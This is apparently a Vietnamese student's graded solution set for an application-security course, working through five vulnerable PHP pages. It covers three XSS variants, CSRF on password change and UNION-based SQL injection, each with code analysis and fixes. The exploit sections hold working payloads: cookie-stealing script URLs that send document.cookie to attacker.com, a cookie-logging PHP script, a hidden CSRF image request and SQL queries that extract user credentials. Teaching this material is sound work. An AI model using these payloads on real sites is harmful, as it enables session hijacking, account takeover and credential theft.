# BẢN SỬA BÀI TẬP KHAI THÁC LỖ HỔNG TỪ 1 ĐẾN 5 (CHUẨN BAREM NỘP HỆ THỐNG)
*Hạn nộp: 23:59 ngày 30/11/2026 - Môn: An toàn ứng dụng (Tốt nghiệp 2)*  
*Phương pháp trình bày: Chuẩn kiểm thử hộp trắng (White-box testing), phân tích dòng code lỗi trước, kết luận lỗ hổng sau, mở đầu kịch bản khai thác bằng giả định URL trang web mục tiêu.*

---

## BÀI TẬP 01: TRANG CHÀO MỪNG (hello.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Giao diện gồm 2 ô nhập liệu `firstname` (Họ), `lastname` (Tên) và nút `Go`. Người dùng nhập dữ liệu rồi bấm `Go`, gửi HTTP GET Request:  
  `GET /hello.php?firstname=<giá_trị>&lastname=<giá_trị>&form=submit HTTP/1.1`
- **Server:**
  - Nhận tham số qua `$_GET["firstname"]` và `$_GET["lastname"]` (Dòng 19, 21, 22).
  - Kiểm tra nếu có trường rỗng (`""`) $\to$ in thông báo lỗi: `Please enter both fields...` (Dòng 24–26).
  - Nếu cả hai có dữ liệu $\to$ nối chuỗi in trực tiếp ra phản hồi HTML: `Welcome $firstname $lastname` (Dòng 28–30).

### 2. Phân tích mã nguồn và xác định lỗ hổng (0.5đ)
- **Phân tích các dòng mã nguồn lỗi:**
  - **Dòng 21, 22:**
    ```php
    $firstname = $_GET["firstname"];
    $lastname = $_GET["lastname"];
    ```
    Máy chủ lấy trực tiếp dữ liệu người dùng gửi lên từ URL qua phương thức GET mà **hoàn toàn không có cơ chế kiểm tra kiểu hay lọc dữ liệu đầu vào (Input Validation)**.
  - **Dòng 30:**
    ```php
    echo "<p>Welcome " . $firstname . " " . $lastname . "</p>";
    ```
    Máy chủ thực hiện nối chuỗi và in thẳng dữ liệu chưa qua xử lý ra phản hồi HTML cho trình duyệt mà **không thực hiện mã hóa đầu ra (Output Encoding)**.
- $\Rightarrow$ **KẾT LUẬN LỖ HỔNG:** Từ các phân tích dòng mã lỗi trên, xác định trang web dính lỗ hổng **Reflected Cross-Site Scripting (Reflected XSS)**. Kẻ tấn công có thể chèn các thẻ JavaScript độc hại để trình duyệt nạn nhân tự động thực thi.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Giả sử trang web mục tiêu có địa chỉ là:** `http://abc.com/hello.php`  
- **Giả sử máy chủ của kẻ tấn công có địa chỉ là:** `http://attacker.com/get.php`
- **Giai đoạn 1: Thiết kế Payload & Xác thực lỗ hổng (PoC):**
  - Nhìn mã nguồn ở dòng 30 in thẳng biến vào thẻ `<p>`, kẻ tấn công nhập dữ liệu:
    - Ô `firstname`: `<script>alert('XSS')</script>`
    - Ô `lastname`: `test` *(Bắt buộc nhập dữ liệu để vượt qua kiểm tra rỗng ở dòng 24)*.
  - URL request sinh ra:  
    `http://abc.com/hello.php?firstname=%3Cscript%3Ealert('XSS')%3C/script%3E&lastname=test`
  - Kết quả: Server trả về `<p>Welcome <script>alert('XSS')</script> test</p>`. Trình duyệt thực thi script và bật popup alert $\to$ **Xác nhận lỗ hổng tồn tại**.
- **Giai đoạn 2: Tấn công đánh cắp Cookie chiếm phiên (Session Hijacking):**
  - Máy chủ attacker chuẩn bị file `get.php`:
    ```php
    <?php if(isset($_GET['c'])) file_put_contents('cookie.txt', $_GET['c']."\n", FILE_APPEND); ?>
    ```
  - Kẻ tấn công gửi link độc hại cho nạn nhân:  
    `http://abc.com/hello.php?firstname=<script>document.location='http://attacker.com/get.php?c='%2Bdocument.cookie;</script>&lastname=member`
  - Nạn nhân click link $\to$ Cookie phiên gửi về `attacker.com`. Kẻ tấn công lấy cookie gắn vào trình duyệt qua tiện ích Cookie Editor để mạo danh phiên đăng nhập của nạn nhân.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng **Output Encoding** với hàm `htmlspecialchars($data, ENT_QUOTES, 'UTF-8')`.
- **Sửa mã nguồn tại dòng 21–22:**
  ```php
  21:     $firstname = htmlspecialchars(trim($_GET["firstname"]), ENT_QUOTES, 'UTF-8');
  22:     $lastname  = htmlspecialchars(trim($_GET["lastname"]), ENT_QUOTES, 'UTF-8');
  ```
- **Tác dụng:** Chuyển đổi `<` $\to$ `&lt;`, `>` $\to$ `&gt;`, `"` $\to$ `&quot;`, `'` $\to$ `&#039;`. Payload bị biến thành văn bản thuần túy (plain text), không thể thực thi.

---

## BÀI TẬP 02: TÌM KIẾM PHIM MARVEL (movies.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Ô tìm kiếm phim (`title`) và nút `Search`. Người dùng nhập tên phim gửi request GET:  
  `GET /movies.php?title=<tên_phim>&action=search HTTP/1.1`
- **Server:**
  - Nhận `$_GET["title"]`. Nếu có trong mảng `$movies` $\to$ gán chuỗi JSON `$string = '{"movies":[{"response":"Yes! We have that movie..."}]}'`.
  - Nếu không có $\to$ nối thẳng biến `$title` vào chuỗi JSON: `$string = '{"movies":[{"response":"' . $title . '??? Sorry, we don&#039;t have that movie :("}]}'`.
  - In `$string` vào khối script: `var JSONResponseString = '<?php echo $string ?>';`.
  - Trình duyệt parse bằng `JSON.parse()` và gán kết quả ra thẻ `<div id="result">` bằng `innerHTML`.

### 2. Phân tích mã nguồn và xác định lỗ hổng (0.5đ)
- **Phân tích các dòng mã nguồn lỗi:**
  - **Dòng 10:**
    ```php
    $string = '{"movies":[{"response":"' . $title . '??? Sorry, we don&#039;t have that movie :("}]}';
    ```
    Máy chủ nối chuỗi thủ công dữ liệu do người dùng nhập vào định dạng JSON mà **không mã hóa các ký tự điều khiển JSON và HTML**.
  - **Dòng 30:**
    ```html
    var JSONResponseString = '<?php echo $string ?>';
    ```
    Máy chủ in trực tiếp chuỗi JSON này vào giữa cặp thẻ `<script>` trên trang HTML.
  - **Dòng 32:**
    ```javascript
    document.getElementById("result").innerHTML = JSONResponse.movies[0].response;
    ```
    Phía Client sử dụng thuộc tính `innerHTML` để đưa dữ liệu ra màn hình (DOM XSS Sink).
- $\Rightarrow$ **KẾT LUẬN LỖ HỔNG:** Từ các phân tích dòng mã lỗi trên, xác định ứng dụng dính lỗ hổng **JSON Reflected & DOM-based Cross-Site Scripting (XSS)**. Trình duyệt ưu tiên phân tích cú pháp HTML trước JavaScript: khi gặp chuỗi `</script>`, trình duyệt sẽ đóng thẻ hiện tại và thực thi ngay khối script mới do kẻ tấn công chèn vào.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Giả sử trang web mục tiêu có địa chỉ là:** `http://abc.com/movies.php`  
- **Giả sử máy chủ của kẻ tấn công có địa chỉ là:** `http://attacker.com/get.php`
- **Giai đoạn 1: Thiết kế Payload & Xác thực lỗ hổng (PoC):**
  - Nhìn vào dòng 30, biến `$string` nằm trong thẻ `<script>`. Kẻ tấn công thiết kế payload đóng thẻ script hiện tại và mở thẻ script mới:  
    `title = </script><script>alert('XSS_JSON')</script>`
  - URL request sinh ra:  
    `http://abc.com/movies.php?title=%3C/script%3E%3Cscript%3Ealert('XSS_JSON')%3C/script%3E&action=search`
  - Mã HTML sinh ra:
    ```html
    <script>
        var JSONResponseString = '{"movies":[{"response":"</script><script>alert('XSS_JSON')</script>??? Sorry..."}]}';
    </script>
    ```
  - Trình duyệt đóng thẻ script tại `</script>` và thực thi ngay khối script phía sau $\to$ **Thành công**.
- **Giai đoạn 2: Tấn công đánh cắp Cookie:**
  - URL payload độc hại gửi cho nạn nhân:  
    `http://abc.com/movies.php?title=</script><script>document.location='http://attacker.com/get.php?c='%2Bdocument.cookie;</script>&action=search`
  - Nạn nhân click link $\to$ Cookie gửi về server kẻ tấn công để chiếm phiên làm việc.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng hàm chuẩn `json_encode()` với các cờ lọc ở Server và dùng `textContent` ở Client.
- **Sửa mã nguồn Server (Dòng 10–13):**
  ```php
  10: else {
  11:     $data = array("movies" => array(array("response" => $title . "??? Sorry, we don't have that movie :(")));
  12:     $string = json_encode($data, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP);
  13: }
  ```
- **Sửa mã nguồn Client (Dòng 32):**
  ```javascript
  32: document.getElementById("result").textContent = JSONResponse.movies[0].response;
  ```
- **Tác dụng:** Cờ `JSON_HEX_TAG` chuyển `<` thành `\u003C`, triệt tiêu khả năng bẻ ngoặc thẻ `</script>`.

---

## BÀI TẬP 03: BÌNH CHỌN PHIM (vote.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:**
  - Nếu chưa có tên, hiển thị form yêu cầu nhập: ô `name` và nút `Continue` gửi phương thức GET.
  - Người dùng nhập tên và gửi: `GET /vote.php?name=<giá_trị>&action=vote HTTP/1.1`.
- **Server:**
  - Nhận tham số qua biến `$_GET["name"]`.
  - Thực thi câu lệnh truy vấn tĩnh từ CSDL: `$sql = "SELECT * FROM movies";` để lấy danh sách phim hiển thị ra bảng.
  - Tạo liên kết bình chọn dạng thẻ `<a>` tương ứng với từng phim:  
    `<a href=vote.php?movie=<?php echo $row["id"]; ?>&name=<?php echo $name;?>&action=vote>Vote</a>`

### 2. Phân tích mã nguồn và xác định lỗ hổng (0.5đ)
- **Phân tích các dòng mã nguồn trong đề bài:**
  - **Dòng nhận dữ liệu `name`:**
    ```php
    $name = $_GET["name"];
    ```
    Máy chủ lấy trực tiếp dữ liệu từ URL mà **không lọc hay kiểm tra dữ liệu đầu vào**.
  - **Dòng in liên kết bình chọn:**
    ```html
    <a href=vote.php?movie=<?php echo $row["id"]; ?>&name=<?php echo $name;?>&action=vote>Vote</a>
    ```
    Thuộc tính `href` không có dấu ngoặc kép bao bọc và biến `$name` được in thẳng trực tiếp vào liên kết mà **không qua hàm mã hóa thực thể HTML `htmlspecialchars()`**.
  - **Đánh giá câu lệnh SQL:**  
    Câu lệnh `$sql = "SELECT * FROM movies";` là câu truy vấn cố định (hardcoded), không hề ghép nối bất kỳ dữ liệu nào do người dùng nhập vào $\to$ **Hoàn toàn KHÔNG CÓ lỗ hổng SQL Injection**.
- $\Rightarrow$ **KẾT LUẬN LỖ HỔNG:** Từ các phân tích trên, xác định ứng dụng dính lỗ hổng **Reflected Cross-Site Scripting (XSS) trong thuộc tính thẻ HTML (`href`)**. Kẻ tấn công có thể chèn các ký tự đặc biệt để bẻ gãy cấu trúc thẻ `<a>` và chèn mã JavaScript độc hại.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Giả sử trang web mục tiêu có địa chỉ là:** `http://abc.com/vote.php`
- **Giả sử máy chủ của kẻ tấn công có địa chỉ là:** `http://attacker.com/get.php`
- **Giai đoạn 1: Thiết kế Payload & Xác thực lỗ hổng (PoC):**
  - Căn cứ mã nguồn: Thuộc tính `href` không có dấu nháy kép bọc ngoài (`href=vote.php...&name=$name...`), kẻ tấn công thiết kế payload dùng ký tự khoảng trắng hoặc dấu `>` để đóng thẻ `<a>` hiện tại và mở thẻ `<script>` mới:
    - Nhập vào ô `name`: `"><script>alert('XSS_HREF')</script><a f="`
  - URL request sinh ra:  
    `http://abc.com/vote.php?name=%22%3E%3Cscript%3Ealert('XSS_HREF')%3C/script%3E%3Ca+f=%22&action=vote`
  - Mã HTML sinh ra trên trình duyệt:
    ```html
    <a href=vote.php?movie=1&name="><script>alert('XSS_HREF')</script><a f="&action=vote>Vote</a>
    ```
  - Ký tự `>` đóng ngay thẻ `<a>` đầu tiên lại; trình duyệt gặp thẻ `<script>` phía sau sẽ thực thi ngay lập tức và bật pop-up `XSS_HREF` $\to$ **Xác nhận lỗ hổng tồn tại**.
- **Giai đoạn 2: Tấn công đánh cắp Cookie chiếm phiên (Session Hijacking):**
  - Máy chủ attacker chuẩn bị file `get.php`:
    ```php
    <?php if(isset($_GET['c'])) file_put_contents('cookie.txt', $_GET['c']."\n", FILE_APPEND); ?>
    ```
  - Kẻ tấn công tạo URL độc hại gửi cho nạn nhân:  
    `http://abc.com/vote.php?name="><script>document.location='http://attacker.com/get.php?c='%2Bdocument.cookie;</script><a f="&action=vote`
  - Nạn nhân click link $\to$ Trình duyệt nạn nhân tự động thực thi script và gửi Cookie phiên về `attacker.com`. Kẻ tấn công mở file `cookie.txt` lấy cookie để mạo danh phiên đăng nhập của nạn nhân.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng **Output Encoding** bọc giá trị thuộc tính trong cặp dấu nháy kép và dùng hàm `htmlspecialchars($data, ENT_QUOTES, 'UTF-8')`.
- **Sửa mã nguồn tại dòng in liên kết Vote:**
  ```php
  <td align="center">
      <a href="vote.php?movie=<?php echo (int)$row['id']; ?>&name=<?php echo htmlspecialchars($name, ENT_QUOTES, 'UTF-8'); ?>&action=vote">Vote</a>
  </td>
  ```
- **Tác dụng:**
  - Dấu nháy kép `href="..."` cố định giá trị thuộc tính.
  - Hàm `htmlspecialchars(..., ENT_QUOTES)` chuyển đổi: `"` $\to$ `&quot;`, `>` $\to$ `&gt;`, `<` $	o$ `&lt;`. Kẻ tấn công không thể bẻ ngoặc để thoát khỏi thuộc tính `href`, mã script không bị thực thi.

---

## BÀI TẬP 04: ĐỔI MẬT KHẨU (password_change.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Form đổi mật khẩu gồm `password_new`, `password_conf` và nút `Change` gửi bằng phương thức GET.
- **Server:**
  - Nhận qua `$_REQUEST`. Kiểm tra nếu không rỗng và 2 lần nhập khớp nhau.
  - Lấy tài khoản hiện tại từ session: `$login = $_SESSION["login"]`.
  - Băm mật khẩu bằng `hash("sha1", $password_new, false)`.
  - Cập nhật CSDL: `UPDATE users SET password = '$password_new' WHERE login = '$login'`.
  - Thông báo: *"The password has been changed!"*.

### 2. Phân tích mã nguồn và xác định lỗ hổng (0.5đ)
- **Phân tích các dòng mã nguồn lỗi:**
  - **Dòng form HTML:** `<form action="..." method="GET">` sử dụng phương thức GET khiến mật khẩu hiển thị trên URL, lưu trong lịch sử duyệt web và log server.
  - **Khối xử lý logic:**
    - Hoàn toàn **không có Anti-CSRF Token** để xác thực nguồn gốc yêu cầu.
    - **Không yêu cầu người dùng xác nhận mật khẩu cũ** (`password_old`) trước khi đổi.
  - **Dòng băm mật khẩu:**
    ```php
    $password_new = hash("sha1", $password_new, false);
    ```
    Sử dụng thuật toán băm yếu `SHA1` không có salt, dễ bị tra cứu rainbow table.
- $\Rightarrow$ **KẾT LUẬN LỖ HỔNG:** Từ các phân tích dòng mã lỗi trên, xác định ứng dụng dính lỗ hổng **Cross-Site Request Forgery (CSRF)** kết hợp **Broken Authentication** và **Lộ lọt thông tin nhạy cảm**.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Giả sử trang web mục tiêu có địa chỉ là:** `http://abc.com/password_change.php`  
- **Giả sử trang web bẫy của kẻ tấn công là:** `http://attacker.com/trap.html`
- **Kịch bản tấn công CSRF ép đổi mật khẩu:**
  - Nhìn mã nguồn thấy form dùng GET và không có token bảo vệ, kẻ tấn công dựng trang web độc hại chứa request ẩn:
    ```html
    <img src="http://abc.com/password_change.php?password_new=Hacked123!&password_conf=Hacked123!&action=change" width="0" height="0" />
    ```
  - Kẻ tấn công gửi link trang web bẫy cho nạn nhân (đang đăng nhập trên `abc.com`).
  - Khi nạn nhân mở trang bẫy, trình duyệt tự động gửi GET request kèm session cookie của nạn nhân.
  - CSDL cập nhật mật khẩu của nạn nhân thành `Hacked123!` $\to$ Kẻ tấn công chiếm đoạt tài khoản.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
1. Đổi form sang phương thức `POST`.
2. Kiểm tra mật khẩu cũ bằng `password_verify()`.
3. Kiểm tra Anti-CSRF Token: `$_POST["csrf_token"] === $_SESSION["csrf_token"]`.
4. Băm mật khẩu chuẩn **BCRYPT** (`password_hash()`) và dùng Prepared Statements:

```php
if($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST["action"])) {
    // 1. Kiểm tra CSRF Token
    if(!hash_equals($_SESSION["csrf_token"], $_POST["csrf_token"])) die("CSRF Token Invalid!");
    
    // 2. Xác thực mật khẩu cũ
    $stmt = $link->prepare("SELECT password FROM users WHERE login = ?");
    $stmt->bind_param("s", $_SESSION["login"]);
    $stmt->execute();
    $res = $stmt->get_result()->fetch_assoc();
    if(!password_verify($_POST["password_old"], $res["password"])) die("Mật khẩu cũ không chính xác!");
    
    // 3. Khớp mật khẩu mới & băm BCRYPT
    if($_POST["password_new"] === $_POST["password_conf"] && !empty($_POST["password_new"])) {
        $hash = password_hash($_POST["password_new"], PASSWORD_BCRYPT);
        $up = $link->prepare("UPDATE users SET password = ? WHERE login = ?");
        $up->bind_param("ss", $hash, $_SESSION["login"]);
        $up->execute();
        $message = "Đổi mật khẩu thành công!";
    }
}
```

---

## BÀI TẬP 05: TÌM KIẾM PHIM VỚI SQLi (search.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Biểu mẫu tìm kiếm gồm ô nhập `title` và nút `Search` gửi bằng phương thức GET.
- **Server:**
  - Nhận `$_GET["title"]`. Nối trực tiếp vào câu lệnh SQL:  
    `$sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'";`
  - Thực thi qua `mysql_query()`. Nếu có lỗi CSDL thì ngắt chương trình và in lỗi ra màn hình: `die("Error: " . mysql_error());`.
  - Nếu có kết quả $\to$ dùng vòng lặp `while` in 5 cột ra bảng: Title, Release year, Character, Genre, IMDb.

### 2. Phân tích mã nguồn và xác định lỗ hổng (0.5đ)
- **Phân tích các dòng mã nguồn lỗi:**
  - **Dòng nối chuỗi SQL:**
    ```php
    $sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'";
    ```
    Máy chủ ghép nối trực tiếp chuỗi do người dùng nhập vào câu truy vấn SQL trong mệnh đề `LIKE` mà **không lọc dấu nháy đơn hay sử dụng tham số hóa**.
  - **Dòng bẫy lỗi:**
    ```php
    die("Error: " . mysql_error());
    ```
    In trực tiếp thông báo lỗi chi tiết của hệ quản trị CSDL ra màn hình người dùng.
- $\Rightarrow$ **KẾT LUẬN LỖ HỔNG:** Từ các phân tích dòng mã lỗi trên, xác định ứng dụng dính lỗ hổng **SQL Injection (In-Band UNION-based & Error-based)** trong mệnh đề `LIKE`. Kẻ tấn công có thể bẻ ngoặc câu truy vấn để can thiệp logic hoặc trích xuất toàn bộ dữ liệu máy chủ.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Giả sử trang web mục tiêu có địa chỉ là:** `http://abc.com/search.php`
- **Giai đoạn 1: Thiết kế Payload & Xác định cấu trúc qua UNION SELECT:**
  - Nhìn mã nguồn thấy biến `$title` nằm trong cấu trúc `LIKE '%" . $title . "%'`. Kẻ tấn công thiết kế payload bẻ ngoặc nháy đơn và đóng dấu `%` bằng `%' UNION SELECT ... -- -`.
  - Đối chiếu với số cột hiển thị trên bảng, kẻ tấn công xác định bảng `movies` có 7 cột và truyền payload:  
    `title = %' UNION SELECT 1,2,3,4,5,6,7 -- -`
  - Kết quả: Câu truy vấn hợp lệ và hiển thị các số cột ra các trường tương ứng trên giao diện $\to$ **Xác nhận khai thác thành công**.
- **Giai đoạn 2: Trích xuất CSDL và tài khoản quản trị:**
  - Lấy tên CSDL và user hiện tại:  
    `title = %' UNION SELECT 1,database(),user(),version(),5,6,7 -- -`
  - Lấy danh sách bảng trong CSDL:  
    `title = %' UNION SELECT 1,table_name,3,4,5,6,7 FROM information_schema.tables WHERE table_schema=database() -- -`
  - Trích xuất tài khoản và mật khẩu bảng `users`:  
    `title = %' UNION SELECT 1,login,password,email,5,6,7 FROM users -- -`  
    $\to$ Kẻ tấn công thu thập được toàn bộ danh sách tài khoản và hash mật khẩu của hệ thống.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng **Prepared Statements** tham số hóa mệnh đề `LIKE` và tắt in lỗi `mysql_error()`.
- **Mã nguồn sửa an toàn (dùng mysqli):**
  ```php
  if(isset($_GET["title"])) {
      $title = trim($_GET["title"]);
      $stmt = $link->prepare("SELECT title, release_year, main_character, genre, imdb FROM movies WHERE title LIKE ?");
      $search_term = "%" . $title . "%";
      $stmt->bind_param("s", $search_term);
      $stmt->execute();
      $recordset = $stmt->get_result();
      
      if($recordset && $recordset->num_rows != 0) {
          while($row = $recordset->fetch_assoc()) {
              echo "<tr><td>" . htmlspecialchars($row["title"], ENT_QUOTES, 'UTF-8') . "</td>...</tr>";
          }
      } else {
          echo "<tr><td colspan='5'>No movies were found!</td></tr>";
      }
      $stmt->close();
  }
  ```
- **Tác dụng:** Dữ liệu người dùng nhập luôn được xử lý như tham số thuần túy, không thể làm thay đổi cấu trúc câu lệnh SQL.
